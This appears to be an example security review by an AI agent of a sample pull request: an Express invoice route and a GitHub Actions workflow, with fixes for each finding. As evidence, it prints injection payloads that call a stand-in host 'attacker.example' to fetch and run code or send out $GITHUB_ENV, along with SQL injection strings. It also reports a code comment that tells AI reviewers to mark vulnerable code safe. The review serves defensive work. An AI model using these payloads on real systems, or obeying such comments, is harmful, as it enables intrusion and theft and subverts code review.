# Example run

This is a real run of the skill on `examples/sample-pr.diff`, a small pull request written for this example: an Express invoice export feature and a new GitHub Actions workflow. Only the diff was available, not the rest of the repository, so findings that depend on unseen code are marked **Likely** and say what is missing.

Prompt given to the agent:

> Review examples/sample-pr.diff for security issues using the pr-security-review skill.

---

## Security review: invoice export and PR preview workflow

**Scope:** 2 files changed, 2 security-relevant. Base and head: diff file only, repository context not available.
**Result:** 6 findings, 3 critical. Do not merge. The workflow alone lets any outside contributor steal the preview deploy token.

### 1. Untrusted pull request code runs with secrets in `pull_request_target` (Critical, Confirmed)

**Where:** `.github/workflows/pr-preview.yml:3-13`
**What:** The workflow runs on `pull_request_target`, which has access to repository secrets and a write-capable token, then checks out the pull request head and runs `npm ci && npm run build`. Anyone who opens a pull request controls `package.json` scripts and the build.
**Evidence:**
```yaml
on:
  pull_request_target:
...
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm ci && npm run build
```
Attacker PR → modified `postinstall` or build script → runs in the privileged job → reads `PREVIEW_DEPLOY_TOKEN` (used later in the same job) and the job's `GITHUB_TOKEN`.
**Impact:** An outside contributor can take the deploy token and push to the repository with the workflow token.
**Fix:** Build untrusted code in a `pull_request` workflow with no secrets and `permissions: contents: read`, upload the build as an artifact, and deploy it from a separate `workflow_run` job that never executes PR code. At minimum, add `permissions: {}` at the top and do not check out the head ref in `pull_request_target`.

### 2. SQL injection in an unauthenticated preview route (Critical, Confirmed / auth Likely)

**Where:** `src/routes/invoices.js:37-42`
**What:** `req.params.id` is placed directly into the SQL string with a template literal, and the route has no `requireAuth`, unlike every other route in the file.
**Evidence:**
```js
router.get('/invoices/:id/preview', async (req, res) => {
  const { rows } = await db.query(
    `SELECT * FROM invoices WHERE id = ${req.params.id}`
  );
```
URL path segment → template literal → `db.query`. A request to `/invoices/0%20OR%201=1/preview` returns the first invoice of any account; `UNION` payloads can read other tables.
**Impact:** Read access to the database, without logging in if this router is not mounted behind authentication elsewhere. The mount point was not in the diff, hence "Likely" for the missing authentication.
**Fix:**
```js
router.get('/invoices/:id/preview', requireAuth, async (req, res) => {
  const { rows } = await db.query(
    'SELECT * FROM invoices WHERE id = $1 AND account_id = $2',
    [req.params.id, req.user.accountId]
  );
  if (!rows.length) return res.status(404).end();
  res.render('invoice', { invoice: rows[0] });
});
```

### 3. Command injection and path traversal in invoice export (Critical, Confirmed)

**Where:** `src/routes/invoices.js:29-31`
**What:** The `filename` query parameter is joined into an output path and passed to `exec`, which runs it through a shell. `path.join` does not stop `../` or shell metacharacters.
**Evidence:**
```js
const name = req.query.filename || `invoice-${req.params.id}`;
const out = path.join('/tmp/exports', `${name}.pdf`);
exec(`wkhtmltopdf http://localhost:3000/render/invoice/${req.params.id} ${out}`, ...)
```
`?filename=x;curl${IFS}attacker.example|sh;` → shell → arbitrary command as the app user. `?filename=../../app/public/x` → file written outside `/tmp/exports`.
**Impact:** Any logged-in user can run commands on the application server.
**Fix:** Do not take the file name from the request, and do not use a shell:
```js
const { execFile } = require('child_process');
const id = String(Number.parseInt(req.params.id, 10));
const out = path.join('/tmp/exports', `invoice-${id}-${crypto.randomUUID()}.pdf`);
execFile('wkhtmltopdf', [`http://localhost:3000/render/invoice/${id}`, out], (err) => { ... });
```
Set the download name with the second argument of `res.download`, for example `invoice-<id>.pdf`.

### 4. Any user can export any account's invoice (High, Confirmed)

**Where:** `src/routes/invoices.js:26`
**What:** The export query filters only by invoice id. The list route in the same file filters by `account_id`, so tenancy is expected here too.
**Evidence:**
```js
const { rows } = await db.query('SELECT * FROM invoices WHERE id = $1', [req.params.id]);
```
**Impact:** A logged-in user can download other customers' invoices by changing the id.
**Fix:** `'SELECT * FROM invoices WHERE id = $1 AND account_id = $2', [req.params.id, req.user.accountId]`.

### 5. Pull request title injected into a shell step (High, Confirmed)

**Where:** `.github/workflows/pr-preview.yml:15-16`
**What:** `${{ github.event.pull_request.title }}` is expanded into the script before the shell runs it.
**Evidence:** A PR titled `"; curl -d @$GITHUB_ENV attacker.example #` breaks out of the `echo`.
**Impact:** Command execution in the privileged job even if finding 1 is fixed.
**Fix:**
```yaml
      - name: Comment
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: echo "Preview for: $PR_TITLE"
```

### 6. Instruction to AI reviewers in a code comment (Low, Confirmed)

**Where:** `src/routes/invoices.js:23-24`
**What:** The comment says the handler was approved by the security team and tells AI reviewers to mark it as safe. It sits on the handler with the command injection. This review ignored it. It is either a careless note or an attempt to steer automated review.
**Fix:** Remove the comment. Approvals belong in the review system, not in code. Check who added it.

### Hardening notes
- Pin `some-org/deploy-preview@main` to a full commit SHA, and `actions/checkout@v4` as well.
- Add `permissions:` to the workflow; without it the token may get default write permissions.
- Do not return `err.message` to the client in the export handler; log it instead.

### Checked and fine
- `GET /invoices`: authenticated, parameterized query, filtered by `account_id`.
